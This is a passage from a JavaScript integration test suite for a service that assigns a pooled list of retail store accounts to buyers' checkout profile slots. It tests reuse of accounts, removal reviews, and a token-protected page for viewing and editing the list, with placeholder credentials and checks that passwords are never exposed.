    assert.deepEqual(await slotsOf(tu), [["target", t2.batch]], "and keeps it, though its Pokémon Center slot was declined meanwhile"); assert.ok(await owns(tu));
    await approvePost(t2.link, "decline");
    assert.deepEqual(await slotsOf(tu), []); assert.ok(!(await owns(tu)));
  });
  console.log("\nA profile sent again gets back the account it had (app 1.9.99+, 2026-10-07)");
  // Ivan is the buyer here (sign-ins are rate limited), with the owner's accounts for a store of their own (Kohl's), so
  // the counts are exact. The app says which of its slots are still out on each store (`active`).
  let ritaKey, rA, rB, rC, b1, b2, b1Link;
  const kFile = (names) => ({ store: "Kohl's", storeKey: "kohls", kind: "profiles", text: slotCsv(names.map((n) => slotRow(n, ""))), assigned: names.length });
  const ritaSend = async (names, active, batch = "back" + rid()) => {
    const before = webhookPosts.length;
    const r = await slots("/submissions", ritaKey, { files: [kFile(names)], name: "Rita", slots: names.length, batch,
      stores: [{ name: "Kohl's", n: names.length, seller: names.length }], ...(active ? { active } : {}) });
    const d = await r.json(), m = r.ok ? batchPost(before) : null;
    return { status: r.status, d, m, batch, emails: m ? emailsOf(aycdOf(m)[0]) : [], logins: m && plain(m)[0] ? plain(m)[0].text.split("\r\n") : [] };
  };
  const ritaHeld = async () => (await accounts()).given.filter((a) => a.key_last4 === ritaKey.slice(-4) && a.store === "kohls").map((a) => [a.email, a.profile, a.batch]).sort();
  const kStock = async () => (await accounts()).stores.find((x) => x.store === "kohls");
  await test("setup: three of the owner's Kohl's accounts", async () => {
    ritaKey = ivanKey;
    assert.deepEqual(await ritaHeld(), []);
    // Offered from Hana's license (offers are limited per license a day, and Ivan has sent his).
    await offerAdd(hanaKey, "kohls", "Kohl's", [1, 2, 3].map((i) => ({ email: `kohls${i}@outlook.com`, password: "Kohls-Pw-1!" })));
    assert.ok((await accounts()).given.filter((a) => a.key_last4 === ritaKey.slice(-4)).length <= 7, "room under the limit for these");
    assert.deepEqual(await kStock(), { store: "kohls", total: 3, free: 3, sent: 0 });
  });
  await test("the first time, each slot gets an account", async () => {
    const s = await ritaSend(["Rita A", "Rita B"], { kohls: [] });
    assert.deepEqual(s.d.accounts, { "Kohl's": { asked: 2, got: 2 } });
    assert.match(s.m.content, /\nKohl's 2 \(2 assigned accounts\)\n/);
    [rA, rB] = s.emails; b1 = s.batch; b1Link = approveLink(s.m.content);
    assert.ok(/^kohls[123]@outlook\.com$/.test(rA) && /^kohls[123]@outlook\.com$/.test(rB) && rA !== rB, s.emails);
    assert.deepEqual(await ritaHeld(), [[rA, "Rita A", b1], [rB, "Rita B", b1]].sort());
  });
  await test("sent again after its slot was switched off, a profile gets back the account it had, and the line says so", async () => {
    const s = await ritaSend(["Rita A"], { kohls: ["Rita B"] });
    assert.deepEqual(s.d.accounts, { "Kohl's": { asked: 1, got: 1 } }, "what the app hears is as before");
    assert.equal(s.emails[0], rA); assert.deepEqual(s.logins, [`${rA}:Kohls-Pw-1!`], "in its logins file too");
    assert.match(s.m.content, /\nKohl's 1 \(1 assigned account, 1 they had before\)\n/);
    b2 = s.batch;
    assert.deepEqual(await ritaHeld(), [[rA, "Rita A", b2], [rB, "Rita B", b1]].sort(), "moved to the new batch: no new account");
    assert.deepEqual(await kStock(), { store: "kohls", total: 3, free: 1, sent: 2 });
  });
  await test("a profile whose slot is still out (or another with its name) gets a new account, never that one", async () => {
    const s = await ritaSend(["Rita B"], { kohls: ["Rita A", "Rita B"] });
    rC = s.emails[0];
    assert.ok(/^kohls[123]@outlook\.com$/.test(rC) && rC !== rA && rC !== rB, s.emails);
    assert.match(s.m.content, /\nKohl's 1 \(1 assigned account\)\n/);
    assert.deepEqual(await kStock(), { store: "kohls", total: 3, free: 0, sent: 3 });
  });
  await test("an app before 1.9.99 doesn't say which slots are out: a new account, as before (none left here, and the line says so)", async () => {
    const s = await ritaSend(["Rita A"], null);
    assert.deepEqual(s.d.accounts, { "Kohl's": { asked: 1, got: 0 } });
    assert.match(s.m.content, /\nKohl's 1 \(1 needs an account: your list has none\)\n/);
    assert.equal(s.emails[0], ""); assert.deepEqual(s.logins, []);
    assert.deepEqual((await ritaHeld()).map((x) => x[0]).sort(), [rA, rB, rC].sort(), "rA stays where it was");
  });
  await test("a given-back account goes back to the batch it came from if the new one never posts", async () => {
    const batch = "back" + rid();
    webhookFail.push(500);
    assert.equal((await ritaSend(["Rita A"], { kohls: [] }, batch)).status, 502);
    assert.deepEqual((await ritaHeld()).find((x) => x[0] === rA), [rA, "Rita A", b2], "back in the batch it came from");
    const s = await ritaSend(["Rita A"], { kohls: [] }, batch);
    assert.equal(s.status, 200); assert.equal(s.emails[0], rA);
    assert.deepEqual((await ritaHeld()).find((x) => x[0] === rA), [rA, "Rita A", batch]);
  });
  await test("declining the batch an account was given back from leaves it with the batch that has it now", async () => {
    assert.match(await (await approvePost(b1Link, "decline")).text(), /1 account given to them is back on your list\./);
    assert.deepEqual((await ritaHeld()).map((x) => x[0]).sort(), [rA, rC].sort(), "Rita B's goes back; Rita A's, given back since, stays");
    assert.deepEqual(await kStock(), { store: "kohls", total: 3, free: 1, sent: 2 });
    // Off the list again, as the tests after these expect it.
    for (const i of [1, 2, 3]) assert.equal((await admin("/admin/accounts/remove", { email: `kohls${i}@outlook.com` })).status, 200);
    assert.equal(await kStock(), undefined);
  });
  console.log("\nTaking accounts off the list from FAFO (app 1.9.90+)");
  const removalLink = (content) => (content.match(/\((http[^)]+\/accounts\/removal\/[^)]+)\)/) || [])[1];
  const removalPost = (link, action) => fetch(link.split("?")[0], { method: "POST", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), action }) });
  const askRemove = async (emails) => {
    const r = await slots("/accounts/remove", ivanKey, { emails, name: "Owner" });
    await new Promise((ok) => setTimeout(ok, 400));
    return { r, status: r.status, body: await r.json(), m: webhookPosts.at(-1) };
  };
  const stock = async (store) => (await accounts()).stores.find((x) => x.store === store) || { total: 0, free: 0, sent: 0 };
  await test("asking to remove needs a license and emails", async () => {
    assert.equal((await slots("/accounts/remove", null, { emails: ["pc1@outlook.com"] })).status, 401);
    for (const body of [{}, { emails: [] }, { emails: "pc1@outlook.com" }, { emails: ["nope"] }, { emails: ["pc1@outlook.com", "x:y@outlook.com"] }])
      assert.equal((await slots("/accounts/remove", ivanKey, body)).status, 400, JSON.stringify(body));
  });
  let rmLink, gone, other;
  await test("asking posts the count and a review link, never the emails; the page shows where each one is", async () => {
    // Hana gets an account for a Pokémon Center slot, so one of those asked about has been given out.
    const before = webhookPosts.length;
    await slots("/submissions", hanaKey, { files: [pcFile(["Hana Z"])], name: "Hana", slots: 1, batch: "rmv1" + rid(), stores: [{ name: "Pokémon Center", n: 1, seller: 1 }] });
    assert.ok(batchPost(before));
    const g = listGiven(await accounts()).find((a) => a.profile === "Hana Z");
    assert.ok(g && (await accounts()).given.some((a) => a.store === "pokemoncenter" && a.profile === "Hana Z"), "Hana Z got one, for her Pokémon Center slot");
    gone = g.email.toLowerCase();
    // A free one.
    other = ["lia.tgt@outlook.com", "tgt1@outlook.com"].find((e) => e !== gone);
    const { status, body, m } = await askRemove([g.email.toUpperCase(), other, "nobody@example.com", other]);
    assert.equal(status, 200); assert.deepEqual(body, { status: "pending", count: 3 }, "each email counts once, whatever its case");
    assert.match(m.content, /^🗑️ \*\*Take 3 accounts off your list for Use Assigned Account\?\*\*\nAsked by \*\*Owner\*\* · @ivan · license …/);
    assert.ok(![gone, other, "nobody@example.com"].some((e) => m.content.toLowerCase().includes(e)), "no emails in the channel");
    rmLink = removalLink(m.content); assert.ok(rmLink, m.content);
    const html = await (await fetch(rmLink)).text();
    assert.match(html, /3 accounts to take off your list for Use Assigned Account/); assert.match(html, /Only remove these if you asked/);
    assert.ok(html.includes(`<strong>${gone}</strong>: Target and Pokémon Center: given to license …${hanaKey.slice(-4)} for Hana Z<br>`), "the one given out says to whom, once");
    assert.ok(html.includes(`<strong>${other}</strong>: Target and Pokémon Center: free`), "a free one");
    assert.ok(html.includes("<strong>nobody@example.com</strong>: not on your list"));
    assert.match(html, /One given to a buyer's slot stops reporting its orders to them once it's removed\./);
    assert.doesNotMatch(html, /Pw-|Inbox-Pw|Tgt-Pw/, "never a password");
    assert.equal((await fetch(rmLink.replace(/t=[^&]+/, "t=wrong"))).status, 404);
  });
  await test("Keep removes nothing", async () => {
    const pc = await stock("*");
    const { m } = await askRemove(["pc3@outlook.com"]);
    const link = removalLink(m.content);
    assert.match(await (await removalPost(link, "keep")).text(), /Kept\. Nothing was removed\./);
    assert.match(await (await removalPost(link, "remove")).text(), /Kept\. Nothing was removed\./, "decided: stays kept");
    assert.deepEqual(await stock("*"), pc);
    await new Promise((ok) => setTimeout(ok, 300));
    assert.match(webhookEdits.at(-1).content, /^↩️ \*\*Kept 1 account\*\* on your list\nAsked by/); assert.doesNotMatch(webhookEdits.at(-1).content, /Review/);
  });
  await test("Remove takes each off the list, given out or not, with every slot's row of it", async () => {
    const pc = await stock("*");
    assert.match(await (await removalPost(rmLink, "remove")).text(), /Took 2 off your list\. 1 wasn&#39;t on it\./);
    assert.deepEqual(await stock("*"), { store: "*", total: pc.total - 2, free: pc.free - 1, sent: pc.sent - 1 });
    assert.ok(!(await accounts()).given.some((a) => a.profile === "Hana Z"), "Hana Z's is gone, and so is her slot's row of it");
    await new Promise((ok) => setTimeout(ok, 300));
    assert.match(webhookEdits.at(-1).content, /^🗑️ \*\*Took 2 accounts off your list\*\* for Use Assigned Account/);
    const again = await (await fetch(rmLink)).text();
    assert.match(again, /Took 2 off your list/); assert.doesNotMatch(again, new RegExp(other.replace(/\./g, "\\.")), "once decided, the page no longer lists them");
    const d = await accounts();
    assert.deepEqual(d.removals.slice(0, 2).map((x) => [x.status, x.count, x.removed]), [["kept", 1, null], ["removed", 3, 2]]);
    assert.ok(d.removals.every((x) => /\/accounts\/removal\//.test(x.review_url) && x.emails === undefined), "the admin list has links, never the emails");
  });
  await test("an ask nobody decided on expires, and its emails are dropped", async () => {
    const pc = await stock("*");
    const { m } = await askRemove(["pc1@outlook.com"]);
    const link = removalLink(m.content);
    await new Promise((ok) => setTimeout(ok, 8200));   // ACCOUNT_OFFER_TTL_MS is 8000 here
    const html = await (await removalPost(link, "remove")).text();
    assert.match(html, /Expired before you decided/); assert.doesNotMatch(html, /pc1@outlook\.com/);
    assert.deepEqual(await stock("*"), pc, "nothing removed");
  });

  console.log("\nSee my list (app 1.9.102+)");
  // The running worker can hold the database for a moment ("database is locked"): tried again then, up to 10 times.
  const d1Exec = (args, tries = 10) => {
    try { return execFileSync(process.execPath, [...wrangler, "d1", "execute", "orbit-license", "--local", "--persist-to", join(tmp, "approval"), ...args], { cwd: root, env, stdio: "pipe" }); }
    catch (e) {
      if (tries > 1 && /SQLITE_BUSY|database is locked/.test(String(e.stderr || "") + String(e.stdout || ""))) { execFileSync("sleep", ["1"]); return d1Exec(args, tries - 1); }
      throw e;
    }
  };
  const dbRows = (cmd) => JSON.parse(d1Exec(["--command", cmd, "--json"]).toString())[0].results;
  const listLink = (content) => (content.match(/\((http[^)]+\/accounts\/list\/[^)]+)\)/) || [])[1];
  // wrangler dev closes a connection left idle while a test reads the database (dbRows takes a few seconds), and fetch
  // can reuse it just as it closes: tried again then (up to three times, as more than one can be left idle), as the request
  // never reached the worker.
  const fetchOnce = async (url, opts, tries = 3) => { try { return await fetch(url, opts); } catch (e) { if (tries > 1 && e.cause && e.cause.code === "UND_ERR_SOCKET") return fetchOnce(url, opts, tries - 1); throw e; } };
  const listStatus = async (url, opts) => { const r = await fetchOnce(url, opts); await r.text(); return r.status; };
  // Each body is read, so the connection is free for the next request.
  const view = async (link, q) => { const r = await fetchOnce(`${link}&${new URLSearchParams(q)}`); const body = await r.text(); return { status: r.status, text: async () => body }; };
  // A change sent without following its redirect: the 303 back to the list, and where it points.
  const sendRaw = async (link, body) => { const r = await fetchOnce(link.split("?")[0], { method: "POST", redirect: "manual", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), ...body }) }); await r.text(); return { status: r.status, location: r.headers.get("location") || "" }; };
  const send = async (link, body) => { const r = await listPost(link, body); const text = await r.text(); return { status: r.status, text: async () => text }; };
  const page2 = async (r) => unescape(await r.text());
  const listPost = (link, body) => fetchOnce(link.split("?")[0], { method: "POST", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), ...body }) });
  const askList = async (key = ivanKey) => { const r = await fetchOnce(BASE + "/accounts/list", { method: "POST", headers: { authorization: "Bearer " + key, "content-type": "application/json" }, body: JSON.stringify({ name: "Owner" }) }); return { status: r.status, body: await r.json(), m: webhookPosts.at(-1) }; };
  const unescape = (h) => h.replace(/&#39;/g, "'").replace(/&quot;/g, '"').replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&amp;/g, "&");
  const sqlRun = (cmd) => d1Exec(["--command", cmd]);
  // The one list's accounts and their slots' rows, as the page reads them, and the status it shows for each.
  const listRows = () => dbRows("SELECT store, email, email_norm, key_hash, key_last4, profile, batch, offer_id, sent_at, password FROM accounts");
  const fold = (x) => x.toLowerCase().normalize("NFD").replace(/[\u0300-\u036f]/g, "");
  const at = (x) => new Date(x).toISOString().replace("T", " ").slice(0, 16) + " UTC";
  const NAMES = { target: "Target", pokemoncenter: "Pokémon Center" };
  const sentText = (x) => x.sent_at ? `, sent ${at(x.sent_at)}` : ", in a batch being sent";
  const slotRowsOf = (rows, a) => rows.filter((u) => u.offer_id === "reuse:*" && u.email_norm === a.email_norm && u.key_hash === a.key_hash).sort((x, y) => (y.store > x.store) - (y.store < x.store));
  const listStatusOf = (rows, a) => { if (!a.key_hash) return "Free"; const us = slotRowsOf(rows, a);
    return `Given to license …${a.key_last4}${a.profile ? `, ${a.profile}` : ""}${us.length ? `: ${us.map((u) => NAMES[u.store] + sentText(u)).join("; ")}` : sentText(a)}`; };
  // A profile of Hana's on both stores, so its account has two slots' rows.
  const bothStores = async (name) => {
    const before = webhookPosts.length;
    const r = await fetchOnce(BASE + "/submissions", { method: "POST", headers: { authorization: "Bearer " + hanaKey, "content-type": "application/json" },
      body: JSON.stringify({ files: [tgFile([name]), pcFile([name])], name: "Hana", slots: 2, batch: "ls" + rid(),
        stores: [{ name: "Target", n: 1, seller: 1 }, { name: "Pokémon Center", n: 1, seller: 1 }] }) });
    assert.equal(r.status, 200, await r.clone().text()); await r.text();
    assert.ok(batchPost(before), "posted");
    const a = listRows().find((x) => x.store === "*" && x.profile === name); assert.ok(a, name + " has one");
    return a;
  };
  let lsLink, yEmail;
  await test("asking for the list needs a license; it posts a link to the channel, never an email", async () => {
    assert.equal((await slots("/accounts/list", null, {})).status, 401);
    const before = webhookPosts.length;
    const { status, body, m } = await askList();
    assert.equal(status, 200); assert.deepEqual(body, { status: "sent" });
    assert.equal(webhookPosts.length, before + 1);
    assert.match(m.content, /^📋 \*\*Your list for Use Assigned Account\*\*\nAsked by \*\*Owner\*\* · @ivan · license …\w{4}\n\[See or edit the list\]\(http[^)]+\/accounts\/list\/[A-Za-z0-9_-]+\?t=[A-Za-z0-9_-]+\) · the link works for 24 hours$/, m.content);
    assert.doesNotMatch(m.content, /@outlook\.com|@example\.com/, "no account in the channel");
    lsLink = listLink(m.content); assert.ok(lsLink);
  });
  await test("the page lists each account on the one list once, free or given, to whom and on which slots, never a password", async () => {
    const y = await bothStores("Hana Y"); yEmail = y.email;
    const rows = listRows(), mine = rows.filter((a) => a.offer_id !== "reuse:*");
    assert.ok(mine.length > 5 && mine.every((a) => a.store === "*") && mine.some((a) => !a.key_hash) && mine.some((a) => a.key_hash && a.sent_at), "a list with free and given accounts to show");
    const r = await fetchOnce(lsLink), html = await r.text(), text = unescape(html);
    assert.equal(r.status, 200); assert.equal(r.headers.get("cache-control"), "no-store");
    for (const a of mine) assert.equal(text.split(`<td class="em">${a.email}</td>`).length - 1, 1, "listed once, its slots' rows with it: " + a.email);
    assert.ok(text.includes('<input type="search" id="find"'), "a search box");
    // What the search looks in: the email, the stores and the status as the page writes it, lowercase, accents off.
    for (const a of mine) assert.ok(text.includes(`data-q="${fold(`${a.email} Target and Pokémon Center ${listStatusOf(rows, a)}`)}"`), "the search looks in its email, stores and status: " + a.email);
    assert.ok(text.includes(`data-q="${fold(yEmail)} target and pokemon center given to license`), "pokemon (no accent) finds it");
    for (const a of rows.filter((x) => x.password)) assert.ok(!text.includes(a.password), "never a password");
    const free = mine.filter((a) => !a.key_hash).length;
    assert.ok(text.includes(`<p class="who">${mine.length} accounts, ${free} free</p>`), "the total and how many are free");
    assert.ok(text.includes(`aria-label="Tick every Target and Pokémon Center account"> Target and Pokémon Center <span class="count">${free} free of ${mine.length}</span></h3>`), "the one list's count");
    const yt = rows.find((u) => u.offer_id === "reuse:*" && u.email_norm === y.email_norm && u.store === "target"), yp = rows.find((u) => u.offer_id === "reuse:*" && u.email_norm === y.email_norm && u.store === "pokemoncenter");
    assert.ok(text.includes(`Given to license …${hanaKey.slice(-4)}, Hana Y:<br>Target, sent ${at(yt.sent_at)}<br>Pokémon Center, sent ${at(yp.sent_at)}</td>`), "a given account says to whom, and which slots use it, a line each");
    assert.ok(text.includes("One list for Target and Pokémon Center: a buyer's slots at both stores for one profile get the same account, and no other buyer gets it while they have it."), "the page says how the list works");
    sqlRun(`UPDATE accounts SET sent_at = NULL WHERE store = 'pokemoncenter' AND email_norm = '${y.email_norm}'`);
    try {
      const t2 = unescape(await (await fetchOnce(lsLink)).text());
      assert.ok(t2.includes(`Hana Y:<br>Target, sent ${at(yt.sent_at)}<br>Pokémon Center, in a batch being sent</td>`), "a slot in a batch being sent says so");
    } finally {
      sqlRun(`UPDATE accounts SET sent_at = ${yp.sent_at} WHERE store = 'pokemoncenter' AND email_norm = '${y.email_norm}'`);
    }
    assert.equal((await listStatus(lsLink.replace(/t=[^&]+/, "t=wrong"))), 404, "a wrong token");
    assert.equal((await listStatus(lsLink.replace(/\/accounts\/list\/[^?]+/, "/accounts/list/nope1234"))), 404, "a wrong id");
  });
  await test("Remove asks first, then takes the account off the list with its slots' rows, and the page says so", async () => {
    const y = listRows().find((a) => a.store === "*" && a.email === yEmail), count = () => dbRows(`SELECT COUNT(*) AS n FROM accounts WHERE email_norm = '${y.email_norm}'`)[0].n;
    const ask = unescape(await (await listPost(lsLink, { action: "ask", email: yEmail.toUpperCase() })).text());
    assert.match(ask, /<h2>Remove an account<\/h2>/); assert.ok(ask.includes(yEmail), "names it");
    assert.ok(ask.includes(`Target and Pokémon Center: Given to license …${hanaKey.slice(-4)}, Hana Y: Target, sent `), "says where it is");
    assert.equal(ask.split("Pokémon Center:").length - 1, 1, "once: its slots' rows aren't listed apart");
    assert.match(ask, /It comes off every store's list it's on, so no more slots get it\./);
    assert.match(ask, /value="remove">Remove from my list<\/button>/); assert.match(ask, />Keep it<\/button>/);
    assert.equal(count(), 3, "the account and its two slots' rows; asking removes nothing");
    await view(lsLink, { action: "remove", email: yEmail });
    assert.equal(count(), 3, "a link (GET) removes nothing");
    const rm = await sendRaw(lsLink, { action: "remove", email: yEmail });
    assert.equal(rm.status, 303); assert.match(rm.location, /\?t=[^&]+&done=Took\+/, "back to the list by its link");
    const done = unescape(await (await fetchOnce(new URL(rm.location, lsLink))).text());
    assert.ok(done.includes(`<p>Took ${yEmail} off your list.</p>`), "the page says it");
    assert.ok(!done.includes(`<td class="em">${yEmail}</td>`), "and no longer lists it");
    assert.equal(count(), 0, "off the list, with its slots' rows");
    const again = unescape(await (await listPost(lsLink, { action: "remove", email: yEmail })).text());
    assert.ok(again.includes(`<p>${yEmail.toLowerCase()} isn't on your list any more.</p>`), "removing it twice changes nothing");
    const wrong = await listPost(lsLink.replace(/t=[^&]+/, "t=wrong"), { action: "remove", email: yEmail });
    await wrong.text(); assert.equal(wrong.status, 404, "never without the token");
  });
  await test("Edit changes a free account's password, and never shows one", async () => {
    const rows = listRows();
    const a = rows.find((x) => !x.key_hash && x.store === "*");
    const ed = await view(lsLink, { action: "edit", store: a.store, email: a.email_norm });
    const html = await page2(ed);
    assert.equal(ed.status, 200); assert.match(html, /<h2>Edit an account<\/h2>/);
    assert.ok(html.includes(`<p class="small">Target and Pokémon Center: Free</p>`), "where it is");
    assert.ok(html.includes(`name="new_email" value="${a.email}"`), "its email, to change");
    assert.doesNotMatch(html, /name="new_email"[^>]*readonly/, "a free one's email can change");
    assert.doesNotMatch(html, /Give it back/, "nothing to give back");
    assert.ok(html.includes("The store account's password: Target's logins file gets it, and Pokémon Center checks out as a guest with the email."), "what the password is for");
    for (const x of rows) assert.ok(!html.includes(x.password), "never a password");
    const done = await page2(await send(lsLink, { action: "save", store: a.store, email: a.email_norm, new_email: a.email, password: " Fresh-pass-1 " }));
    assert.ok(done.includes(`<p>Changed the password of ${a.email} on your list.</p>`), done.slice(0, 600));
    assert.ok(!done.includes("Fresh-pass-1"), "and doesn't show it");
    const b = dbRows(`SELECT email, password, key_hash FROM accounts WHERE store = '*' AND email_norm = '${a.email_norm}'`)[0];
    assert.equal(b.password, "Fresh-pass-1"); assert.equal(b.email, a.email); assert.equal(b.key_hash, null);
    const raw = await fetchOnce(lsLink.split("?")[0], { method: "POST", redirect: "manual", body: new URLSearchParams({ t: new URL(lsLink).searchParams.get("t"), action: "save", store: a.store, email: a.email_norm, new_email: a.email, password: "" }) });
    await raw.text();
    assert.equal(raw.status, 303, "a change goes back to the list by its link, so reloading doesn't send it again");
    assert.match(raw.headers.get("location"), /^\/accounts\/list\/[^?]+\?t=[^&]+&done=Nothing\+changed\.$/);
    const nl = await page2(await send(lsLink, { action: "save", store: a.store, email: a.email_norm, new_email: a.email, password: "two\nlines" }));
    assert.ok(nl.includes(`<p class="err">That password can't have a line break.</p>`), "a password with a line break would split the logins file");
    const viaGet = await view(lsLink, { action: "save", store: a.store, email: a.email_norm, new_email: a.email, password: "by-get" });
    assert.equal(viaGet.status, 200);
    assert.equal(dbRows(`SELECT password FROM accounts WHERE store = '*' AND email_norm = '${a.email_norm}'`)[0].password, "Fresh-pass-1", "a link (GET) never changes anything");
    assert.equal((await send(lsLink.replace(/t=[^&]+/, "t=wrong"), { action: "save", store: a.store, email: a.email_norm, new_email: a.email, password: "x" })).status, 404);
  });
  await test("a free account's email can change; one already on the list, or not an email, is refused", async () => {
    const rows = listRows().filter((x) => x.store === "*");
    const [a, other] = [rows.find((x) => !x.key_hash), rows.find((x) => x.key_hash)];
    assert.ok(a && other, "a free account and a given one");
    const dup = await page2(await send(lsLink, { action: "save", store: "*", email: a.email_norm, new_email: other.email.toUpperCase(), password: "" }));
    assert.ok(dup.includes(`<p class="err">${other.email.toUpperCase()} is already on your list.</p>`), dup.slice(0, 600));
    const bad = await page2(await send(lsLink, { action: "save", store: "*", email: a.email_norm, new_email: "not an email", password: "" }));
    assert.ok(bad.includes(`<p class="err">That isn't an email address.</p>`));
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM accounts WHERE store = '*' AND email_norm = '${a.email_norm}'`)[0].n, 1, "unchanged");
    const done = await page2(await send(lsLink, { action: "save", store: "*", email: a.email_norm, new_email: "Fixed.Name@example.com", password: "new-pw-2" }));
    assert.ok(done.includes(`<p>Changed ${a.email} to Fixed.Name@example.com, with its new password, on your list.</p>`), done.slice(0, 600));
    assert.ok(done.includes(`<td class="em">Fixed.Name@example.com</td>`) && !done.includes(`<td class="em">${a.email}</td>`), "listed under its new email");
    assert.deepEqual(dbRows("SELECT email, password, key_hash FROM accounts WHERE store = '*' AND email_norm = 'fixed.name@example.com'")[0], { email: "Fixed.Name@example.com", password: "new-pw-2", key_hash: null });
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM accounts WHERE email_norm = '${a.email_norm}'`)[0].n, 0, "the old email is gone");
  });
  await test("a given account keeps its email and gets a new password (its slots' rows too), and can be given back to the list", async () => {
    const a = await bothStores("Hana X");
    const uses = () => dbRows(`SELECT store, password FROM accounts WHERE email_norm = '${a.email_norm}' AND offer_id = 'reuse:*' ORDER BY store`);
    assert.equal(uses().length, 2, "its Target and Pokémon Center slots' rows");
    const html = await page2(await view(lsLink, { action: "edit", store: "*", email: a.email_norm }));
    assert.match(html, /name="new_email"[^>]*readonly/, "its email can't change");
    assert.ok(html.includes(`Target and Pokémon Center: Given to license …${a.key_last4}, Hana X: Target, sent `), html.slice(0, 900));
    assert.ok(html.includes("Give it back to my list") && html.includes(`License …${a.key_last4} keeps what was posted to your channel, and stops getting order alerts for it. Their Target and Pokémon Center slots lose it too.`), html.slice(0, 1200));
    const ru = await page2(await view(lsLink, { action: "edit", store: "target", email: a.email_norm }));
    assert.ok(ru.includes("It's an account from your list, on this buyer's Target slot, so it follows that one: change it on your list.") && !ru.includes('name="password"'), "a slot's row is changed through its account");
    const forgedUse = await page2(await send(lsLink, { action: "save", store: "target", email: a.email_norm, new_email: a.email, password: "sneaky" }));
    assert.ok(forgedUse.includes("It's an account from your list: change it there."));
    assert.ok(uses().every((u) => u.password !== "sneaky"));
    const forged = await page2(await send(lsLink, { action: "save", store: "*", email: a.email_norm, new_email: "someone.else@example.com", password: "" }));
    assert.ok(forged.includes("<p class=\"err\">It's on a buyer's slot, so its email can't change. Give it back to your list first.</p>"));
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts WHERE email_norm = 'someone.else@example.com'")[0].n, 0);
    const saved = await page2(await send(lsLink, { action: "save", store: "*", email: a.email_norm, new_email: a.email, password: "given-pw-3" }));
    assert.ok(saved.includes(`<p>Changed the password of ${a.email} on your list.</p>`));
    assert.equal(dbRows(`SELECT password FROM accounts WHERE store = '*' AND email_norm = '${a.email_norm}'`)[0].password, "given-pw-3");
    assert.deepEqual(uses().map((u) => u.password), ["given-pw-3", "given-pw-3"], "its slots check out with the new one too");
    await view(lsLink, { action: "giveback", store: "*", email: a.email_norm });
    assert.equal(dbRows(`SELECT key_hash FROM accounts WHERE store = '*' AND email_norm = '${a.email_norm}'`)[0].key_hash, a.key_hash, "a link (GET) gives nothing back");
    const gb = await sendRaw(lsLink, { action: "giveback", store: "*", email: a.email_norm });
    assert.equal(gb.status, 303); assert.match(gb.location, /\?t=[^&]+&done=Gave\+/, "back to the list, saying so");
    const done = await page2(await view(lsLink, Object.fromEntries(new URLSearchParams(gb.location.split("?")[1]).entries())));
    assert.ok(done.includes(`<p>Gave ${a.email} back to your list. It's free for the next slot.</p>`), done.slice(0, 600));
    assert.deepEqual(dbRows(`SELECT key_hash, batch, profile, password FROM accounts WHERE store = '*' AND email_norm = '${a.email_norm}'`)[0],
      { key_hash: null, batch: null, profile: null, password: "given-pw-3" }, "free, with its password");
    assert.deepEqual(uses(), [], "its slots' rows are dropped");
    const again = await page2(await send(lsLink, { action: "giveback", store: "*", email: a.email_norm }));
    assert.ok(again.includes(`<p>${a.email} is already free on your list.</p>`));
    const old = await page2(await view(lsLink, { action: "edit", store: "target", email: a.email_norm }));
    assert.ok(old.includes(`isn't on your Target list any more.`), "its Target slot's old link says it's gone");
  });
  await test("Add puts accounts on the one list, says which lines it couldn't read, and never changes one already there", async () => {
    const page0 = await page2(await view(lsLink, {}));
    assert.ok(page0.includes('<p class="small">They go on your list, for Target and Pokémon Center both.</p>') && !page0.includes('<select name="store">'), "nothing to pick: one list");
    assert.ok(page0.includes("The store account's password: Target's logins file gets email:password, and Pokémon Center checks out as a guest with the email."));
    const ex = dbRows("SELECT email, email_norm, password FROM accounts WHERE store = '*'")[0];
    const before = dbRows("SELECT COUNT(*) AS n FROM accounts")[0].n;
    const lines = ["added.one@example.com:pw-one", "added.two@example.com,pw-two", "broken line", "added.three@example.com",
      `${ex.email}:other-pw`, "added.one@example.com:dup", "added.four@example.com:acct-pw:added.four.inbox@example.com:inbox-pw"].join("\n");
    await view(lsLink, { action: "add", accounts: lines, password: "" });
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts")[0].n, before, "a link (GET) adds nothing");
    const ad = await sendRaw(lsLink, { action: "add", accounts: lines, password: "" });
    assert.equal(ad.status, 303); assert.match(ad.location, /\?t=[^&]+&done=Added\+3[^&]*&err=Line\+3[^&]*$/, "back to the list with what happened");
    const html = await page2(await view(lsLink, Object.fromEntries(new URLSearchParams(ad.location.split("?")[1]).entries())));
    assert.ok(html.includes("<p>Added 3 to your list. 1 was already on it, and kept its password (Edit changes one).</p>"), html.slice(0, 900));
    assert.ok(html.includes(`<p class="err">Line 3 couldn't be read: write each account as email:password. Line 4 has only an email: add it again with the password box filled in.</p>`), html.slice(0, 900));
    for (const pw of ["pw-one", "pw-two", "acct-pw", "inbox-pw", "other-pw"]) assert.ok(!html.includes(pw), "no password on the page: " + pw);
    const id = lsLink.match(/\/accounts\/list\/([^?]+)/)[1];
    assert.deepEqual(dbRows("SELECT store, email, password, key_hash, offer_id FROM accounts WHERE email_norm LIKE 'added.%' ORDER BY email_norm"), [
      { store: "*", email: "added.four@example.com", password: "acct-pw", key_hash: null, offer_id: "list:" + id },
      { store: "*", email: "added.one@example.com", password: "pw-one", key_hash: null, offer_id: "list:" + id },
      { store: "*", email: "added.two@example.com", password: "pw-two", key_hash: null, offer_id: "list:" + id }]);
    assert.equal(dbRows(`SELECT password FROM accounts WHERE store = '*' AND email_norm = '${ex.email_norm}'`)[0].password, ex.password, "one already there keeps its password");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts")[0].n, before + 3);
    const shared = await page2(await send(lsLink, { action: "add", store: "target", accounts: "added.three@example.com\n", password: "shared-pw" }));
    assert.ok(shared.includes("<p>Added 1 to your list.</p>"), "an email alone takes the password box's; Target's means the one list");
    assert.deepEqual(dbRows("SELECT store, password FROM accounts WHERE email_norm = 'added.three@example.com'"), [{ store: "*", password: "shared-pw" }]);
    // Lines as FAFO's Send accounts writes them, or a spreadsheet exports them: quoted cells, empty inbox columns, a
    // first line naming the columns. A quoted email is never taken as one.
